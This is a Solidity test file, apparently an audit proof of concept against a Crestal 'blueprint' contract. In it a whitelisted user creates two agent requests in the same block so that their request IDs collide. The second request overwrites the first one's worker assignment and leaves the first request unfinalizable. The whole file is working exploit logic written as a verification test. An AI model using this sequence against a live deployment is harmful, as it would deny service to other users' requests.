// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_185_L05_r1 is ExhibitHarness {
    function _status(bytes32 rid) internal view returns (uint8 st, address worker) {
        (bool ok, bytes memory data) =
            address(blueprint).staticcall(abi.encodeWithSignature("requestDeploymentStatus(bytes32)", rid));
        assertTrue(ok, "status call failed");
        (st, worker) = abi.decode(data, (uint8, address));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        // ---- realistic protocol state set by admin ----
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        // whitelisted user (normal setup for this entry point)
        address user = vm.addr(0xB0B5);
        blueprint.addWhitelistAddress(user);
        nft.mint(user, 1);
        nft.mint(user, 2);

        bytes32 pid = keccak256("L05-collide-project");
        string memory prop = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1fQ";
        string memory url1 = "https://app.crestal.network/req1";
        string memory url2 = "https://app.crestal.network/req2";

        // ---- attack: two whitelist agent creations inside the SAME block ----
        vm.startPrank(user);

        // request #1: private worker pickup, tokenId 1
        bytes32 rid1 = blueprint.createAgentWithWhitelistUsers(pid, prop, workerAddress, url1, 1);
        (uint8 st1, address w1) = _status(rid1);
        assertTrue(w1 == workerAddress, "setup: request #1 not assigned to private worker");

        // request #2: same projectId + same base64Proposal, different tokenId and serverURL,
        // same block.timestamp -> claim says identical requestID is derived and overwrites #1
        bytes32 rid2;
        bool secondOk = false;
        try blueprint.createAgentWithWhitelistUsers(pid, prop, dummyAddress, url2, 2) returns (bytes32 r) {
            secondOk = true;
            rid2 = r;
        } catch {}

        // ---- assert harmful outcome ----
        assertTrue(secondOk, "L05: second same-block agent creation reverted - no collision");
        assertEq(rid1, rid2, "L05: requestIDs differ - no ID collision");

        // requestDeploymentStatus for the shared requestID was overwritten: worker of #1 is gone
        (, address w2) = _status(rid1);
        assertTrue(w2 == dummyAddress, "L05: request #1 worker assignment was not overwritten");

        // request #1 can never be finalized by its designated worker
        vm.stopPrank();
        vm.prank(workerAddress);
        bool finalized = false;
        try blueprint.submitProofOfDeployment(pid, rid1, "proof") {
            finalized = true;
        } catch {}
        assertTrue(!finalized, "L05: overwritten request could still be finalized");
    }
}
